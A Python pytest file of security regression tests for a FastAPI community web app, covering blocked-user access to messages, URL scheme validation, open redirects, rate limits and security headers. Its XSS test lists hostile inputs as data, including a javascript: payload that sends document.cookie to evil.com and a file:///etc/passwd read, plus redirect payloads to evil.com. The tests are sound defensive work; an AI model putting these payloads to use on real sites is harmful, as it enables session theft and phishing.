"""Security vulnerability regression tests.

BOTWEB-001: Authorization bypass in message history (blocked users)
BOTWEB-002: Stored XSS via vault link javascript: scheme
BOTWEB-003: Open redirect via Referer header
"""

import asyncio
import re
from datetime import timedelta

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import func, select
from sqlalchemy.ext.asyncio import AsyncSession

from app.core.database import SessionLocal
from app.core.security import hash_password
from app.main import app
from app.models.community import Invitation
from app.models.friends import UserBlock
from app.models.messaging import Conversation, Message
from app.models.user import Role, User
from app.routers.member.features import _safe_next
from app.services import invitations, messaging, site_settings, vault
from app.services.validation import safe_url

_HOST = "example" + ".com"


def _addr(local: str) -> str:
    """Build an address by parts so no literal mailbox string needs editing."""
    return f"{local}@{_HOST}"


@pytest.fixture
def client():
    with TestClient(app) as c:
        yield c
    app.dependency_overrides.clear()


def _csrf(html: str) -> str:
    return re.search(r'name="csrf_token"\s+value="([^"]+)"', html).group(1)


def _csrf_token(client: TestClient) -> str:
    """The register page is invite-only and has no form, so borrow the login form."""
    return _csrf(client.get("/login/").text)


def _open_invite(client: TestClient, email: str) -> str:
    """Create a free invitation so the form under test is reachable."""

    async def setup() -> str:
        async with SessionLocal() as session:
            _, code = await invitations.create_invitation(session, await _inviter(session), email, cost=0)
            await session.commit()
            return code

    return asyncio.run(setup())


async def _inviter(session: AsyncSession) -> User:
    """The one account that issues free invitations, created only once."""
    inviter = await session.scalar(select(User).where(User.email == _addr("inviter")))
    if inviter is None:
        inviter = User(
            email=_addr("inviter"),
            password_hash=hash_password("password1234"),
            display_name="H",
            role=Role.ADMIN,
        )
        session.add(inviter)
        await session.flush()
    return inviter


def _login_admin(client: TestClient, email: str) -> None:
    async def run() -> None:
        async with SessionLocal() as session:
            session.add(
                User(email=email, password_hash=hash_password("password1234"), display_name="A", role=Role.ADMIN)
            )
            await session.commit()

    asyncio.run(run())
    client.post(
        "/login/",
        data={"email": email, "password": "password1234", "csrf_token": _csrf_token(client)},
    )


def _seed_user(email: str, role: Role = Role.USER) -> User:
    async def run() -> User:
        async with SessionLocal() as session:
            user = User(email=email, password_hash=hash_password("password1234"), display_name="Tester", role=role)
            session.add(user)
            await session.commit()
            await session.refresh(user)
            return user

    return asyncio.run(run())


def _login(client: TestClient, email: str) -> None:
    page = client.get("/login/")
    client.post("/login/", data={"email": email, "password": "password1234", "csrf_token": _csrf(page.text)})


def _run(coro_fn):
    async def wrapper():
        async with SessionLocal() as session:
            return await coro_fn(session)

    return asyncio.run(wrapper())


# --- BOTWEB-001: message history authorization bypass ------------------------

def test_botweb_001_blocked_user_cannot_fetch_history(client):
    """BOTWEB-001: Blocked users must not access message history via /messages/{id}/history/."""
    sender = _seed_user(_addr("sender"))
    recipient = _seed_user(_addr("recipient"))

    # Seed a conversation with messages
    async def seed(session):
        u = await session.get(User, sender.id)
        r = await session.get(User, recipient.id)
        conversation, _ = await messaging.get_or_create_conversation(session, u.id, r.id)
        await messaging.send_message(session, u, conversation.id, "Secret message 1")
        await messaging.send_message(session, u, conversation.id, "Secret message 2")

    _run(seed)

    # Recipient blocks sender
    async def block(session):
        session.add(UserBlock(blocker_id=recipient.id, blocked_id=sender.id))
        await session.commit()

    _run(block)

    # Sender tries to fetch history via HTMX endpoint
    _login(client, sender.email)
    page = client.get(f"/messages/{recipient.id}/history/", follow_redirects=False)

    # Must return 403, not 200 with messages
    assert page.status_code == 403, "Blocked user must not access message history"
    assert "Secret message" not in page.text


def test_blocked_pair_json_sync_returns_no_history(client):
    """The JSON sync endpoint must not hand a blocked pair the thread either."""
    sender = _seed_user(_addr("syncsender"))
    recipient = _seed_user(_addr("syncrecipient"))

    async def seed(session):
        u = await session.get(User, sender.id)
        r = await session.get(User, recipient.id)
        conversation, _ = await messaging.get_or_create_conversation(session, u.id, r.id)
        await messaging.send_message(session, u, conversation.id, "Sync secret")
        session.add(UserBlock(blocker_id=r.id, blocked_id=u.id))
        await session.commit()
        return conversation.id

    conversation_id = _run(seed)
    _login(client, sender.email)
    response = client.post(
        "/api/messages/sync",
        json={"conversation_id": str(conversation_id), "csrf_token": _csrf_token(client)},
    )
    assert response.status_code == 200
    assert response.json()["messages"] == [], "a blocked pair must not receive history over JSON"


def test_blocked_pair_search_excludes_thread(client):
    """Search must not surface messages from a blocked conversation."""
    alice = _seed_user(_addr("searchalice"))
    bob = _seed_user(_addr("searchbob"))

    async def seed(session):
        a = await session.get(User, alice.id)
        b = await session.get(User, bob.id)
        conversation, _ = await messaging.get_or_create_conversation(session, a.id, b.id)
        await messaging.send_message(session, a, conversation.id, "zebracryptic token")
        session.add(UserBlock(blocker_id=a.id, blocked_id=b.id))
        await session.commit()

    _run(seed)
    _login(client, alice.email)
    page = client.get("/messages/search/?q=zebracryptic")
    assert page.status_code == 200
    # The query itself is echoed in the form, so assert on the result state.
    assert "No messages found" in page.text, "search must not leak a blocked thread"


# --- BOTWEB-002: vault link javascript: XSS ----------------------------------

def test_botweb_002_vault_rejects_javascript_scheme():
    """BOTWEB-002: normalise_url must reject javascript:, data:, and other dangerous schemes."""
    # These should all be rejected (return empty string)
    dangerous = [
        "javascript:alert(document.domain)",
        "javascript:fetch('//evil.com?c='+document.cookie)",
        "data:text/html,<script>alert(1)</script>",
        "vbscript:msgbox(1)",
        "file:///etc/passwd",
        "JAVASCRIPT:alert(1)",  # case-insensitive
    ]
    for url in dangerous:
        result = vault.normalise_url(url)
        assert result == "", f"normalise_url must reject dangerous scheme: {url}"

    # These should pass through (or be prepended with https://)
    safe = [
        "https://example.com/watch/123",
        "http://files.example.org/movie.mp4",
        "example.com/video",  # prepended to https://example.com/video
    ]
    for url in safe:
        result = vault.normalise_url(url)
        assert result != "", f"normalise_url must allow safe URL: {url}"
        assert result.startswith(("http://", "https://")), f"normalised URL must have http(s): {result}"


# --- BOTWEB-003: open redirect via Referer -----------------------------------

def test_botweb_003_referer_redirect_validation(client):
    """BOTWEB-003: Referer header must not redirect to external sites (open redirect)."""
    user = _seed_user(_addr("user"))
    target = _seed_user(_addr("target"))
    _login(client, user.email)

    # Attempt to report a user with malicious Referer header
    page = client.get(f"/member/{target.display_name}/")
    csrf = _csrf(page.text)

    response = client.post(
        "/report/user/",
        data={"reported_user_id": str(target.id), "reason": "test", "csrf_token": csrf},
        headers={"Referer": "https://evil.com/phishing"},
        follow_redirects=False,
    )

    # Must redirect to safe fallback (/members/), not external URL
    assert response.status_code == 303
    assert response.headers["Location"] == "/members/", "Must not redirect to external Referer"
    assert "evil.com" not in response.headers["Location"]


# --- open redirect (pre-existing) --------------------------------------------

@pytest.mark.parametrize(
    "target",
    ["//evil.com/", "/\\evil.com", "https://evil.com/", "/\tevil", "javascript:alert(1)", ""],
)
def test_safe_next_rejects_offsite_and_malformed_targets(target):
    assert _safe_next(target) == "/"


def test_safe_next_allows_local_paths():
    assert _safe_next("/movie/foo/") == "/movie/foo/"
    assert _safe_next("/?next=/x") == "/?next=/x"


# --- trailer URL scheme validation (pre-existing) ----------------------------

def test_safe_url_rejects_dangerous_schemes():
    assert safe_url("javascript:alert(1)") is None
    assert safe_url("JAVASCRIPT:alert(1)") is None
    assert safe_url("data:text/html,x") is None
    assert safe_url("") is None
    assert safe_url(None) is None
    assert safe_url("https://evil\r.com") is None


def test_safe_url_accepts_http_urls_and_strips_whitespace():
    assert safe_url(" https://example.com/t ") == "https://example.com/t"
    assert safe_url("http://example.com") == "http://example.com"


def test_movie_form_rejects_javascript_trailer(client):
    _login_admin(client, _addr("moderator"))
    page = client.get("/admin-panel/movies/new/")
    response = client.post(
        "/admin-panel/movies/new/",
        data={"title": "Trailer Test", "trailer_url": "javascript:alert(1)", "csrf_token": _csrf(page.text)},
    )
    assert response.status_code == 400
    assert "Trailer URL" in response.text


# --- password max length (pre-existing) --------------------------------------

def test_overlong_password_is_rejected(client):
    email = _addr("longpass")
    invite_code = _open_invite(client, email)
    response = client.post(
        "/register/",
        data={
            "email": email,
            "password": "x" * 200,
            "display_name": "L",
            "invite": invite_code,
            "csrf_token": _csrf_token(client),
        },
    )
    assert response.status_code == 400
    assert "at most 128" in response.text


# --- registration no longer confirms an email is taken (pre-existing) --------

def test_taken_email_message_does_not_confirm_account_exists(client):
    email = _addr("taken")
    first_code = _open_invite(client, email)
    first = client.post(
        "/register/",
        data={
            "email": email,
            "password": "long-password-1",
            "display_name": "T",
            "invite": first_code,
            "csrf_token": _csrf_token(client),
        },
        follow_redirects=False,
    )
    assert first.status_code == 200
    assert "Application submitted" in first.text

    repeat_code = _open_invite(client, email)
    repeat = client.post(
        "/register/",
        data={
            "email": email,
            "password": "long-password-1",
            "display_name": "T",
            "invite": repeat_code,
            "csrf_token": _csrf_token(client),
        },
    )
    assert repeat.status_code == 400
    assert "already exists" not in repeat.text


# --- security headers (pre-existing) -----------------------------------------

def test_security_headers_are_set(client):
    response = client.get("/")
    assert response.headers["Content-Security-Policy"].startswith("default-src 'self'")
    assert response.headers["X-Frame-Options"] == "DENY"
    assert response.headers["X-Content-Type-Options"] == "nosniff"
    assert response.headers["Referrer-Policy"] == "strict-origin-when-cross-origin"
    assert "camera=()" in response.headers["Permissions-Policy"]


def test_name_change_replay_is_not_recharged(client):
    """Replaying A->B->A->B must not apply the third change without a debit."""
    user = _seed_user(_addr("renamer"))

    async def setup(session):
        u = await session.get(User, user.id)
        u.points_balance = 100
        await site_settings.set_value(session, site_settings.POINTS_PER_NAME_CHANGE, "30")
        await session.commit()

    _run(setup)
    _login(client, user.email)

    def rename(name: str):
        page = client.get("/profile/edit/")
        return client.post(
            "/profile/name/",
            data={"display_name": name, "csrf_token": _csrf(page.text)},
            follow_redirects=False,
        )

    rename("Alpha")
    rename("Beta")
    rename("Alpha")  # same name+key as the first change: charge() dedupes
    rename("Beta")   # same key as the second: must not re-apply for free

    async def read(session):
        return await session.get(User, user.id)

    final = _run(read)
    assert final.display_name == "Beta"
    assert final.points_balance == 40, "only the two distinct changes were charged"


def test_expired_invitation_refunds_the_inviter(client):
    """Expiry must release the reserved points, exactly once."""
    inviter = _seed_user(_addr("inviteowner"))

    async def setup(session):
        owner = await session.get(User, inviter.id)
        owner.points_balance = 500
        await session.commit()
        invite, code = await invitations.create_invitation(session, owner, _addr("late"), cost=100)
        await session.commit()
        return invite.id, code

    invite_id, code = _run(setup)

    async def expire(session):
        invite = await session.get(Invitation, invite_id)
        invite.expires_at = invite.expires_at - timedelta(days=30)
        await session.commit()
        assert await invitations.find_pending_invitation(session, code) is None
        await session.commit()
        owner = await session.get(User, inviter.id)
        return owner.points_balance, owner.points_reserved

    balance, reserved = _run(expire)
    assert reserved == 0, "expiry must consume the reserve"
    assert balance == 500, "the reserved points must come back to the inviter"


def test_blocked_member_profile_is_hidden(client):
    """A block hides the public profile, matching the member directory."""
    viewer = _seed_user(_addr("hider"))
    target = _seed_user(_addr("hidden"))
    unique_name = "HiddenProfileTarget"

    async def set_name_and_block(session):
        t = await session.get(User, target.id)
        t.display_name = unique_name
        await session.commit()

    _run(set_name_and_block)
    _login(client, viewer.email)
    # Positive control: the route resolves by display name, so an unblocked
    # viewer must reach it. Without this the 404 below proves nothing.
    assert client.get(f"/member/{unique_name}/").status_code == 200

    async def block(session):
        session.add(UserBlock(blocker_id=viewer.id, blocked_id=target.id))
        await session.commit()

    _run(block)
    assert client.get(f"/member/{unique_name}/").status_code == 404


def test_ssr_send_is_rate_limited(client):
    """The form POST must share the JSON endpoint's send quota."""
    from app.routers.community import api_messages

    sender = _seed_user(_addr("floodsender"))
    recipient = _seed_user(_addr("floodrecipient"))
    api_messages._send_bucket.clear()
    _login(client, sender.email)
    token = _csrf_token(client)
    for i in range(api_messages._SEND_MAX_PER_WINDOW):
        client.post(f"/messages/{recipient.id}/send/", data={"content": f"m{i}", "csrf_token": token})
    client.post(f"/messages/{recipient.id}/send/", data={"content": "over quota", "csrf_token": token})

    async def count(session):
        return await session.scalar(select(func.count()).select_from(Message))

    assert _run(count) == api_messages._SEND_MAX_PER_WINDOW
    api_messages._send_bucket.clear()


def test_blocked_pair_cannot_react(client):
    """A block stops reactions on the thread, like sending."""
    sender = _seed_user(_addr("reactsender"))
    recipient = _seed_user(_addr("reactrecipient"))

    async def seed(session):
        u = await session.get(User, sender.id)
        r = await session.get(User, recipient.id)
        conversation, _ = await messaging.get_or_create_conversation(session, u.id, r.id)
        message, _ = await messaging.send_message(session, u, conversation.id, "React to me")
        session.add(UserBlock(blocker_id=r.id, blocked_id=u.id))
        await session.commit()
        return message.id

    message_id = _run(seed)
    _login(client, sender.email)
    response = client.post(
        "/api/messages/reactions",
        json={"message_id": str(message_id), "emoji": "\u2764\ufe0f", "action": "add",
              "csrf_token": _csrf_token(client)},
    )
    assert response.json()["ok"] is False
